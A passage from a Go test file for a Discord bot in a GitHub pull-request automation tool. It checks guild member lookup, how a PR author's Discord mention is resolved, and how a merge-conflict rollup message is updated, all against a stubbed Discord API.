			io.WriteString(w, `[{"id":"ch-autobot","guild_id":"g1","name":"autobot","type":0}]`)
		case r.Method == "GET" && strings.Contains(r.URL.Path, "/guilds/g1/members/search"):
			q := strings.ToLower(r.URL.Query().Get("query"))
			switch q {
			case "lukealonso":
				io.WriteString(w, `[{"nick":"luke","user":{"id":"394912327109050378","username":"lukealonso","global_name":"luke"}}]`)
			case "festr":
				io.WriteString(w, `[{"nick":"Festr ᵐƒշ","user":{"id":"777777777777777777","username":"festr_real","global_name":"Festr"}}]`)
			case "luke":
				// Must NOT match "luke123" (not a word boundary).
				io.WriteString(w, `[{"nick":"luke123","user":{"id":"999","username":"luke123","global_name":"luke123"}}]`)
			case "alex":
				// Ambiguous: two different members start with "Alex " -> must return "".
				io.WriteString(w, `[{"nick":"Alex [LIL]","user":{"id":"111","username":"alex1"}},{"nick":"Alex [GPU]","user":{"id":"222","username":"alex2"}}]`)
			default:
				io.WriteString(w, `[]`)
			}
		case r.Method == "POST" && strings.Contains(r.URL.Path, "/channels/ch-autobot/messages"):
			io.WriteString(w, `{"id":"msg-1"}`)
		case r.Method == "PATCH" && strings.Contains(r.URL.Path, "/channels/ch-autobot/messages/msg-1"):
			raw, _ := io.ReadAll(r.Body)
			var payload struct {
				Content string `json:"content"`
			}
			_ = json.Unmarshal(raw, &payload)
			editedText = payload.Content
			io.WriteString(w, `{"id":"msg-1"}`)
		default:
			w.WriteHeader(http.StatusNotFound)
		}
	}))
	t.Cleanup(srv.Close)
	oldAPI := discord.API
	discord.API = srv.URL
	t.Cleanup(func() { discord.API = oldAPI })

	bot := discord.Bot{Token: "tok-test"}
	if uid, err := bot.LookupGuildMemberID(context.Background(), "g1", "festr"); err != nil || uid != "777777777777777777" {
		t.Fatalf("LookupGuildMemberID(festr -> Festr ᵐƒշ) = (%q, %v), want 777777777777777777", uid, err)
	}
	if uid, err := bot.LookupGuildMemberID(context.Background(), "g1", "luke"); err != nil || uid != "" {
		t.Fatalf("LookupGuildMemberID(luke vs luke123) = (%q, %v), want empty", uid, err)
	}
	if uid, err := bot.LookupGuildMemberID(context.Background(), "g1", "alex"); err != nil || uid != "" {
		t.Fatalf("LookupGuildMemberID(ambiguous alex) = (%q, %v), want empty", uid, err)
	}

	// 3. End-to-end formatAuthorDiscordMention:
	//    - lukealonso with PR body "Discord: no username provided" falls back to history/github handle -> <@394912327109050378>
	//    - voipmonitor with newer PR "Discord: voipmonitor" (not on Discord) falls back to older PR "Discord: festr" -> <@777777777777777777>
	e := newEnv(t)
	derek := e.user("derek", true)
	ws, err := e.st.CreateWorkspace("o/r", derek, "flare-autobot", "tok-good")
	if err != nil {
		t.Fatal(err)
	}
	pub, _, _ := ed25519.GenerateKey(nil)
	if err := e.st.SetDiscordBot(ws, "tok-test", hex.EncodeToString(pub), derek); err != nil {
		t.Fatal(err)
	}
	t0 := time.Date(2027, 1, 1, 12, 0, 0, 0, time.UTC)
	_ = e.st.SaveItem(ws.ID, store.Item{Number: 1510, Kind: "pr", State: "open", Author: "voipmonitor", Body: "Discord: festr", Updated: t0}, nil)
	_ = e.st.SaveItem(ws.ID, store.Item{Number: 1600, Kind: "pr", State: "open", Author: "voipmonitor", Body: "Discord: voipmonitor", Updated: t0.Add(time.Hour)}, nil)
	_ = e.st.SaveItem(ws.ID, store.Item{Number: 1700, Kind: "pr", State: "open", Author: "lukealonso", Body: "Discord: no username provided", Updated: t0.Add(2 * time.Hour)}, nil)

	if got := e.ui.formatAuthorDiscordMention(context.Background(), ws, "lukealonso", "Discord: no username provided"); got != "<@394912327109050378>" {
		t.Fatalf("lukealonso mention = %q, want <@394912327109050378>", got)
	}
	if got := e.ui.formatAuthorDiscordMention(context.Background(), ws, "voipmonitor", "Discord: voipmonitor"); got != "<@777777777777777777>" {
		t.Fatalf("voipmonitor mention = %q, want <@777777777777777777>", got)
	}

	// 4. Rollup header upgrade: stale "@lukealonso" header upgrades to "<@394912327109050378>" on next PR.
	e.ui.nowFn = func() time.Time { return t0.Add(3 * time.Hour) }
	key := fmt.Sprintf("discord_author_post/%d/ch-autobot/dc1/lukealonso", ws.ID)
	staleRollup := `{"message_id":"msg-1","header":"@lukealonso Your PR(s) have merge conflicts:","items":[{"number":1700,"url":"https://github.com/o/r/pull/1700"}],"updated_at":"` + t0.Add(2*time.Hour).Format(time.RFC3339) + `"}`
	if err := e.st.SetSetting(key, staleRollup); err != nil {
		t.Fatal(err)
	}
	rs := &runState{
		ws:  ws,
		run: &store.WorkflowRun{},
		it:  &item{number: 1695, author: "lukealonso", url: "https://github.com/o/r/pull/1695"},
	}
	out := e.ui.discordChannelStep(context.Background(), rs, workflow.Node{ID: "dc1"}, "ch-autobot", false, true,
		"<@394912327109050378> Your PR(s) have merge conflicts:\nhttps://github.com/o/r/pull/1695")
	if out.err != nil {
		t.Fatalf("discordChannelStep: %v", out.err)
	}
	if !strings.HasPrefix(editedText, "<@394912327109050378>") || !strings.Contains(editedText, "#1700") || !strings.Contains(editedText, "#1695") {
		t.Fatalf("expected upgraded rollup header with both PRs; got:\n%s", editedText)
	}
}
